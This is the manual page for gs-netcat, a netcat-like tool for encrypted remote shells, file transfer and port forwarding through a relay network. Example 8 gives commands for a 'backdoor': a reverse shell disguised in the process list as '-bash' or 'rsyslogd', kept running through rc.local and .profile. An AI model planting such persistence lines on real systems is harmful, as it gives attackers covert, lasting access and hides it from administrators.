---
title: "gs-netcat(1)"
name: "gs-netcat"
section: "1"
letter: "g"
url: "/docs/linux/man/1-gs-netcat/"
description: "gs-netcat – transfer data, forward traffic and execute commands on a remote host. Securely."
---

<p><code>gs-netcat</code> – transfer data, forward traffic and execute commands on a remote host. Securely.</p> <h2>SYNOPSIS</h2>
<table> <tr> <td><code>gs-netcat</code></td> <td>[<code>-rlgvqwCTSDiu</code>] [<code>-s</code> <var>secret</var>] [<code>-k</code> <var>keyfile</var>] [<code>-L</code> <var>logfile</var>] [<code>-d</code> <var>IP</var>] [<code>-p</code> <var>port</var>] [<code>-e</code> <var>cmd</var>]</td> </tr>
</table><h2>DESCRIPTION</h2>
<p>The <code>gs-netcat</code> utility is a re-implementation of netcat. It allows two or more users to establish a secure TCP connection with each other in a scenario where all users are behind NAT/Firewall and would not be able to connect to each other directly. Typically a connection between one workstation and another workstation on a different Local Area Network.</p>
<p>It uses the Global Socket Relay Network (GSRN) instead of direct TCP connections. Neither workstation needs to open a port in their firewall or accept incoming TCP connections.</p>
<p>The connection is end-2-end encrypted using SRP (RFC 5054) with AES-256 and a 4096 Prime. The GSRN sees only the encrypted traffic.</p>
<p>Common uses include:</p>

<ul> <li>simple TCP proxies</li> <li>PTY shell</li> <li>File transfer</li> <li>a SOCKS ProxyCommand for <a href="/docs/linux/man/1-ssh/">ssh</a>(1)</li> <li>and much, much more.</li>
</ul> <h2>OPTIONS</h2>
<dl> 
<dt><code>-C</code></dt> 
<dd>Disable encryption and use clear-text instead. Use with caution.</dd> 
<dt><code>-d</code> <var>ip</var></dt> 
<dd>Destination IPv4 address for port forwarding.</dd> 
<dt><code>-D</code></dt> 
<dd>Daemon &amp; Watchdog mode. Start <code>gs-netcat</code> as a background process and restart if killed.</dd> 
<dt><code>-e</code> <var>cmd</var></dt> 
<dd>Execute command and send output to the connected client. Needs -l.</dd> 
<dt><code>-g</code></dt> 
<dd>Generate a secure random password and output it to standard output.</dd> 
<dt><code>-i</code></dt> 
<dd>Interactive login shell. The server spawns a true PTY login shell. The client acts as a true PTY client (with Ctrl-C etc working). The client can terminate the session by typing 'Ctrl-e q' at any time or by typing 'exit'. The server supports multiple clients at the same time.</dd> 
<dt><code>-k</code> <var>file</var></dt> 
<dd>A file containing the password.</dd> 
<dt><code>-l</code></dt> 
<dd>Server/Listening mode. The default mode is client.</dd> 
<dt><code>-L</code> <var>file</var></dt> 
<dd>Log file [default: standard out]</dd> 
<dt><code>-p</code> <var>port</var></dt> 
<dd>Port to listen on or to forward traffic to [1-65535].</dd> 
<dt><code>-q</code></dt> 
<dd>Quiet mode. Do not output any warnings or errors.</dd> 
<dt><code>-r</code></dt> 
<dd>Receive-only. Do not send any data. Terminate when no more data is available for reading.</dd> 
<dt><code>-s</code> <var>secret</var></dt> 
<dd>A password chosen by the user. Both users need to use the same password to connect.</dd> 
<dt><code>-S</code></dt> 
<dd>Act as a SOCKS4/4a/5 server. The server acts as a SOCKS4/4a/5 proxy. It allows multiple <code>gs-netcat</code> clients to (securely) relay traffic via the server. Needs -l.</dd> 
<dt><code>-T</code></dt> 
<dd>Use TOR. The <code>gs-netcat</code> tool will connect via TOR to the GSRN. This requires TOR to be installed and running. The IP and PORT of the TOR server can be set using environment variables.</dd> 
<dt><code>-t</code></dt> 
<dd>Connect to the GSRN (only) and check if the peer is listening. Do not connect the peer.</dd> 
<dt><code>-u</code></dt> 
<dd>Use UDP instead of TCP for port forwarding. Needs -p.</dd> 
<dt><code>-v</code></dt> 
<dd>Prints status messages. Use -vv to be more verbose and -vvv to be insanely verbose.</dd> 
<dt><code>-w</code></dt> 
<dd>Client to wait for the listening server to become available.</dd>
</dl> <h2>CONSOLE</h2>
<p>The interactive login shell ( <var>-i</var> ) has a command console. Pressing 'Ctrl-e c' (e for EEEElite) opens the command console. The command console displays the following information:</p>

<ul> <li>Latency (in milliseconds) to the remote host</li> <li>Warning when a user logs into the system or becomes active</li> <li>Data throughput</li> <li>File transfer logs</li>
</ul><p>Type 'help' for a list of available commands.</p><h2>FILETRANSFER</h2>
<p>File transfer is available from the command console. Files are transferred with the permission and modification timestamp unchanged. Partially transferred files are re-started where the transfer was left off. The 'put' command is used for uploading:</p>
<p><code>put foobar.txt</code></p>
<p><code>put $HOME/foobar.txt</code></p>
<p><code>put /tmp/*.log</code></p>
<p><code>put $(find. -type f -name '*.c')</code></p><p>(The above example shows Shell Variable substitution and word expansion) It is possible to limit the amount of path information that is sent as implied directories for each path you specify. You can insert a dot and a slash into the source path, like this:</p><p><code>put /foo/./bar/baz.c</code></p><p>That would create /tmp/bar/baz.c on the remote machine. The 'get' command is used for downloading:</p><p><code>get foobar.txt</code></p>
<p><code>get $(find /var/./ -name '*.log')</code></p><p>Transferring a directory automatically transfers all files and directories within that directory (recursively):</p><p><code>get /var/log</code></p>
<p><code>get /</code></p><p>The first command transfers all directories and files in /var/log/*. The latter command transfers the entire filesystem. Multiple get/put commands can be scheduled at the same time.</p><h2>EXAMPLES</h2>
<p><code>Example 1</code> - Listen for a new connection using the password 'MySecret':</p>
<p><code>$ gs-netcat -s MySecret -l</code></p>
<p>Connect with client using the same password:</p>
<p><code>$ gs-netcat -s MySecret</code></p>
<p><code>Example 2</code> - spawn a PTY login shell when a client connects:</p>
<p><code>$ gs-netcat -s MySecret -l -i</code></p>
<p>Log in to server's interactive shell:</p>
<p><code>$ gs-netcat -s MySecret -i</code></p>
<p>Log in via TOR:</p>
<p><code>$ gs-netcat -s MySecret -i -T</code></p>
<p>Log in via a Socks5 Proxy:</p>
<p><code>$ export GSOCKET_SOCKS_IP=127.0.0.1</code></p>
<p><code>$ export GSOCKET_SOCKS_PORT=1080</code></p>
<p><code>$ gs-netcat -s MySecret -i -T</code></p>
<p><code>Example 3</code> - Execute a command when a client connects:</p>
<p><code>$ gs-netcat -s MySecret -l -e 'echo hello world; id; exit'</code></p>
<p>Connect client to the server:</p>
<p><code>$ gs-netcat -s MySecret</code></p>
<p><code>Example 4</code> - Pipe data from client to server:</p>
<p><code>$ gs-netcat -s MySecret -l -r &gt;warez.tar.gz</code></p>
<p>Client to read 'warez.tar.gz' and pipe it to the server.</p>
<p><code>$ gs-netcat -s MySecret &lt;warez.tar.gz</code></p>
<p><code>Example 5</code> - Server to act as a SOCKS4/4a/5 server:</p>
<p><code>$ gs-netcat -s MySecret -l -S</code></p>
<p>Client to listen on TCP port 1080 and forward any new connection to the server's SOCKS server:</p>
<p><code>$ gs-netcat -s MySecret -p 1080</code></p>
<p><code>Example 6</code> - TCP Port Forward all connections to 192.168.6.7:22. Server:</p>
<p><code>$ gs-netcat -s MySecret -l -d 192.168.6.7 -p 22</code></p>
<p>Client to listen on TCP port 2222 and forward any new connection to the the server. The server then forwards the connection to 192.168.6.7:22.</p>
<p><code>$ gs-netcat -s MySecret -p 2222</code></p>
<p><code>$ ssh -p 2222 root@127.0.0.1</code></p>
<p>The same using 1 command:</p>
<p><code>$ ssh -o ProxyCommand='gs-netcat -s MySecret' root@ignored</code></p>
<p><code>Example 7</code> - Creating an SFTP server using gs-netcat:</p>
<p><code>$ gs-netcat -s MySecret -l -e /usr/lib/sftp-server</code></p>
<p>The sftp-server binary speaks the sftp-protocol to stdin/stdout. The sftp binary also speaks sftp-protocol to stdin/stdout. The tool can be used to connect both via GSRN (encrypted) and access the SFTP server running on the server's side from the client via the GSRN (encrypted).:</p>
<p><code>$ export GSOCKET_ARGS='-s MySecret'</code></p>
<p><code>$ sftp -D gs-netcat</code></p>
<p><code>Example 8</code> - Encrypted Reverse PTY shell hidden as '-bash' in the process list - also known as 'backdoor':</p>
<p><code>$ (GSOCKET_ARGS=&quot;-s MySecret -liqD&quot; exec -a -bash gs-netcat)</code></p>
<p>The following line in /etc/rc.local starts the backdoor after each system reboot:</p>
<p><code>GSOCKET_ARGS=&quot;-s MySecret -liqD&quot; HOME=/root TERM=xterm-256color SHELL=&quot;/bin/bash&quot; /bin/bash -c &quot;cd $HOME; exec -a rsyslogd /usr/local/bin/gs-netcat&quot;</code></p>
<p>The following line in /etc/rc.local starts a port-forward to 127.0.0.1:22:</p>
<p><code>GSOCKET_ARGS=&quot;-k MySecret2 -lqD -d 127.1 -p22&quot; /bin/bash -c &quot;exec -a rsyslogd /usr/local/bin/gs-netcat&quot;</code></p>
<p>The following line in the user's ~/.profile starts the backdoor (once) when the user logs in. All in one line:</p>
<p><code>killall -0 gs-netcat 2&gt;/dev/null || (GSOCKET_ARGS=&quot;-s MySecret3 -liqD&quot; SHELL=/bin/bash exec -a -bash /usr/local/bin/gs-netcat)</code></p>
<p>The '(...)' brackets start a sub-shell which is then replaced (by exec) with the gs-netcat process. The process is hidden (as -bash) from the process list.</p>
<p>Client to connect to the backdoor:</p>
<p><code>$ gs-netcat -s MySecret -i</code></p> <h2>ENVIRONMENT</h2>
<p>The following environment variables can be set to control the behavior of <code>gs-netcat</code></p>
<p><code>GSOCKET_SOCKS_IP</code></p>
<p><code>Specify the IP address of the TOR server (or any other SOCKS server). Use together with -T. Default is 127.0.0.1.</code></p>
<p><code>GSOCKET_SOCKS_PORT</code></p>
<p><code>The port number of the TOR server (or any other SOCKS server). Use together with -T. Default is 9050.</code></p>
<p><code>GSOCKET_ARGS</code></p>
<p><code>A string containing additional command line parameters. First the normal command line parameters are processed and then the command line parameters from GSOCKET_ARGS.</code></p> <h2>SECURITY</h2>
<p>Passing the password as command line parameter is not secure. Consider using the -k option or GSOCKET_ARGS or enter the password when prompted:</p>

<p><code>$ gs-netcat -k &lt;file&gt;</code></p>

<p><code>$ export GSOCKET_ARGS=&quot;-s MySecret&quot;</code></p>
<p><code>$ gs-netcat</code></p>
<p><code>1.</code> The security is end-2-end. This means from User-2-User (and not just to the GSRN). The GSRN relays only (encrypted) data to and from the users.</p>
<p><code>2.</code> The session is 256 bit and ephemeral. It is freshly generated for every session and generated randomly (and is not based on the password). It uses OpenSSL's SRP with AES-256 and a 4096 Prime.</p>
<p><code>3.</code> The password can be 'weak' without weakening the security of the session. A brute force attack against a weak password requires a new TCP connection for every guess.</p>
<p><code>4.</code> Do not use stupid passwords like 'password123'. Malice might pick the same (stupid) password by chance and connect. If in doubt use gs-netcat -g to generate a strong one. Alice's and Bob's password should at least be strong enough so that Malice can not guess it by chance while Alice is waiting for Bob to connect.</p>
<p><code>5.</code> If Alice shares the same password with Bob and Charlie and either one of them connects then Alice can not tell if it is Bob or Charlie who connected.</p>
<p><code>6.</code> Assume Alice shares the same password with Bob and Malice. When Alice stops listening for a connection then Malice could start to listen for the connection instead. Bob (when opening a new connection) can not tell if he is connecting to Alice or to Malice. Use -a &lt;token&gt; if you worry about this. TL;DR: When sharing the same password with a group larger than 2 then it is assumed that everyone in that group plays nicely. Otherwise use SSH over the GS/TLS connection.</p>
<p><code>7.</code> SRP has Perfect Forward Secrecy. This means that past sessions can not be decrypted even if the password becomes known.</p> <h2>NOTES</h2>
<p>The latest version is available from https://github.com/hackerschoice/gsocket/.</p> <h2>SEE ALSO</h2>
<p>gsocket(1), gs-sftp(1), gs-mount(1), blitz(1), <a href="/docs/linux/man/1-nc/">nc</a>(1), <a href="/docs/linux/man/1-socat/">socat</a>(1)</p> <h2>BUGS</h2>
<p>Efforts have been made to have <code>gs-netcat</code> &quot;do the right thing&quot; in all its various modes. If you believe that it is doing the wrong thing under whatever circumstances, please notify me (skyper@thc.org) and tell me how you think it should behave.</p>
